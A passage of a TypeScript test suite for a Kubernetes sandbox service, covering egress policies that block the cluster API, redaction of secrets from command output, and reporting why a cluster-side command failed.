      SAGAX_SANDBOXD_TLS_INSECURE: "1", SAGAX_SANDBOX_K8S_SECRETS_ENCRYPTED: "true", SAGAX_SANDBOX_K8S_NETWORK_POLICY: "enforced",
      SAGAX_SANDBOX_AUDIT_LOG: auditFile,
    };
    const sandbox = sandboxdConfigFromEnv(processEnv);
    const { k8s } = kubernetesSandboxConfigFromEnv(processEnv, sandbox);
    const cluster = memoryCluster();
    const pending: K8sClient = {
      ...cluster.client,
      async request(method, path, body) {
        const answer = await cluster.client.request(method, path, body);
        const obj = answer.body as Obj;
        if (obj?.kind === "Pod") obj.status = { phase: "Pending" };
        return answer;
      },
    };
    let clock = 0;
    const api = kubernetesApi(sandbox, k8s, pending, createSandboxAudit({ file: auditFile }), { now: () => clock, sleep: async (ms) => { clock += ms; } });
    const service = new SandboxService(api, sandbox, () => clock);
    await service.installEgressPolicy();
    const refusal = await service.ensure(person).catch((error: unknown) => error);
    expect(refusal).toBeInstanceOf(SandboxError);
    expect(refusal).toMatchObject({ status: 503, code: SANDBOX_STARTING_CODE });
    // 2026-10-26: while the Pod waits, a status read says it is on its way
    // up (the screen shows "starting", never off) and starts nothing more.
    const pods = () => [...cluster.objects.keys()].filter((path) => path.includes("/pods/")).length;
    const before = pods();
    const status = await service.status(person);
    expect(status).toMatchObject({ state: "stopped", starting: true });
    expect(pods()).toBe(before);
  });
});

function policyExcept(policy: Obj | undefined): string[] {
  const egress = ((policy?.spec as Obj | undefined)?.egress ?? []) as { to: { ipBlock: { except?: string[] } }[] }[];
  return egress[0]?.to[0]?.ipBlock.except ?? [];
}

describe("the cluster API is denied to every sandbox", () => {
  it("denies the API in new policies and moves every existing one when the API moves", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sagax-k8s-deny-"));
    const { service, objects, api, sandbox } = harness(dir);
    await service.installEgressPolicy();
    expect(await api.setHostDeny(["198.51.100.20/32"])).toBe(0);
    expect((await service.ensure(person)).state).toBe("running");
    const path = `/apis/networking.k8s.io/v1/namespaces/sandboxes/networkpolicies/${sandboxNames(person).network}`;
    expect(policyExcept(objects.get(path))).toContain("198.51.100.20/32");
    expect(policyExcept(objects.get(path))).toEqual(expect.arrayContaining(sandbox.egressDeny));
    // The cluster restarted: same name, a new public address.
    expect(await api.setHostDeny(["203.0.113.10/32"])).toBe(1);
    expect(policyExcept(objects.get(path))).toContain("203.0.113.10/32");
    expect(policyExcept(objects.get(path))).not.toContain("198.51.100.20/32");
    expect(policyExcept(objects.get(path))).toEqual(expect.arrayContaining(sandbox.egressDeny));
    // Unchanged: nothing written.
    expect(await api.setHostDeny(["203.0.113.10/32"])).toBe(0);
    // The default deny keeps its shape.
    const defaultDeny = objects.get("/apis/networking.k8s.io/v1/namespaces/sandboxes/networkpolicies/sagax-default-deny");
    expect((defaultDeny!.spec as Obj).egress).toBeUndefined();
    expect(sandboxEgress([])).toEqual([{ to: [{ ipBlock: { cidr: "0.0.0.0/0" } }] }]);
  });
});

// #3440: under many bots of one person at once, commands into the person's
// environment answered "exit 1" with no output, or "the provisioner failed":
// the cluster's own reason (a failure status with no exit code, a stream
// closed before any status, a refused exec) was dropped on the way.
describe("an exec the cluster did not complete says why (#3440)", () => {
  async function wsServer(onConnection: (socket: import("ws").WebSocket) => void): Promise<{ client: K8sClient; close: () => Promise<void> }> {
    const dir = mkdtempSync(join(tmpdir(), "sagax-k8s-ws-"));
    const tls = selfSignedCert(dir);
    const server = createServer(tls);
    const wss = new WebSocketServer({ server });
    wss.on("connection", onConnection);
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    const port = (server.address() as AddressInfo).port;
    return {
      client: kubernetesClient({ server: `https://127.0.0.1:${port}`, ca: tls.cert }),
      close: async () => { wss.close(); await new Promise<void>((resolve) => server.close(() => resolve())); },
    };
  }

  it.each(["environment value", "long argument"])("masks a configured %s before cutting streamed stderr", async (source) => {
    const secret = "fixture=private-example-suffix";
    const padding = "x".repeat(5 * 1024 - 16);
    const running = await wsServer((socket) => {
      // Wait for stdin, so the client has installed its exec stream handlers.
      socket.on("message", (data: Buffer) => {
        if (data.subarray(1).toString("utf8") !== "start") return;
        socket.send(Buffer.concat([Buffer.from([2]), Buffer.from(secret.slice(0, 14))]));
        socket.send(Buffer.concat([Buffer.from([2]), Buffer.from(secret.slice(14) + padding)]));
        socket.send(Buffer.concat([Buffer.from([3]), Buffer.from('{"status":"Failure","details":{"causes":[{"reason":"ExitCode","message":"127"}]}}')]));
        socket.close();
      });
    });
    const dir = mkdtempSync(join(tmpdir(), "sagax-k8s-"));
    try {
      const { sandbox, k8s, audit } = harness(dir);
      const api = kubernetesApi(sandbox, k8s, running.client, audit);
      const stream = await api.execStream("nimbus", {
        Cmd: source === "long argument" ? ["demo-bin", secret] : ["demo-bin"],
        Env: source === "environment value" ? [`DEMO_VALUE=${secret}`] : [],
        User: "1000",
        WorkingDir: "/workspace",
        reportStdioEnded: true,
      });
      let output = "";
      stream.on("data", (frame: Buffer) => { output += frame.toString("utf8"); });
      stream.write("start");
      await once(stream, "close");
      expect(JSON.parse(output)).toEqual({ sagaxStdioEnded: true, exitCode: 127, stderr: `[redacted]${padding}` });
    } finally {
      await running.close();
    }
  });

  it("reads a failure status with no exit code as the cluster's reason", () => {
    expect(execStatusFailure('{"status":"Success"}')).toBeNull();
    expect(execStatusFailure('{"status":"Failure","reason":"NonZeroExitCode","details":{"causes":[{"reason":"ExitCode","message":"2"}]}}')).toBeNull();
    expect(execStatusFailure('{"status":"Failure","message":"error dialing backend: dial tcp 10.0.0.4:10250: i/o timeout","reason":"InternalError"}')).toBe("error dialing backend: dial tcp 10.0.0.4:10250: i/o timeout");
    expect(execStatusFailure('{"status":"Failure"}')).toBe("the cluster refused the command without a reason");
  });

  it("keeps the message of a failure status, and of a stream closed before any status", async () => {
    const failed = await wsServer((socket) => {
      socket.send(Buffer.concat([Buffer.from([3]), Buffer.from(JSON.stringify({ status: "Failure", message: "error dialing backend: i/o timeout", reason: "InternalError" }))]));
      socket.close();
    });
    try {
      const result = await failed.client.exec("sandboxes", "sagax-user-x", ["echo", "ok"]);
      expect(result.failure).toBe("error dialing backend: i/o timeout");
    } finally { await failed.close(); }

    const dropped = await wsServer((socket) => { socket.close(1011, "stream reset"); });
    try {
      const result = await dropped.client.exec("sandboxes", "sagax-user-x", ["echo", "ok"]);
      expect(result.exitCode).toBeNull();
      expect(result.failure).toContain("closed before the command answered (close 1011: stream reset)");
    } finally { await dropped.close(); }

    const answered = await wsServer((socket) => {
      socket.send(Buffer.concat([Buffer.from([1]), Buffer.from("ok\n")]));
      socket.send(Buffer.concat([Buffer.from([3]), Buffer.from(JSON.stringify({ status: "Success" }))]));
      socket.close();
    });
    try {
      const result = await answered.client.exec("sandboxes", "sagax-user-x", ["echo", "ok"]);
      expect(result).toMatchObject({ exitCode: 0 });
      expect(result.failure).toBeUndefined();
    } finally { await answered.close(); }
  });

  it("keeps the reason of an exec the API server refused", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sagax-k8s-ws-"));
    const tls = selfSignedCert(dir);
    const server = createServer(tls);
    server.on("upgrade", (_request, socket) => {
      const body = JSON.stringify({ kind: "Status", status: "Failure", message: "Too many requests, please try again later.", reason: "TooManyRequests", code: 429 });
      socket.end(`HTTP/1.1 429 Too Many Requests\r\nContent-Type: application/json\r\nContent-Length: ${Buffer.byteLength(body)}\r\nConnection: close\r\n\r\n${body}`);
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    try {
      const port = (server.address() as AddressInfo).port;
      const client = kubernetesClient({ server: `https://127.0.0.1:${port}`, ca: tls.cert });
      await expect(client.exec("sandboxes", "sagax-user-x", ["echo", "ok"])).rejects.toThrow("exec refused (429): Too many requests, please try again later.");
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });

  it("the provisioner answers the bot with that reason instead of exit 1 or 'the provisioner failed'", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sagax-k8s-why-"));
    let answer: () => Promise<Awaited<ReturnType<K8sClient["exec"]>>> = async () => ({ stdout: Buffer.alloc(0), stderr: Buffer.alloc(0), exitCode: 1, failure: "error dialing backend: i/o timeout" });
    const { service, auditFile } = harness(dir, () => answer());
    await service.installEgressPolicy();
    await service.ensure(person);
    const exec: ToolExec = { exec: (input) => service.exec(person, input), overQuota: async () => false };
    const first = await callUserSandboxTool("run_command", { command: "echo ok" }, exec);
    expect(first.isError).toBe(true);
    expect(JSON.stringify(first.content)).toContain("the server environment did not run the command: error dialing backend: i/o timeout");
    answer = async () => { throw new Error("exec refused (429): Too many requests"); };
    const second = await callUserSandboxTool("run_command", { command: "echo ok" }, exec);
    expect(JSON.stringify(second.content)).toContain("the server environment did not run the command: exec refused (429): Too many requests");
    await expect(service.exec(person, { argv: ["true"] })).rejects.toMatchObject({ status: 502, code: "exec_failed" });
    expect(readFileSync(auditFile, "utf8")).toContain("\"reason\":\"not_run\"");
  });
});
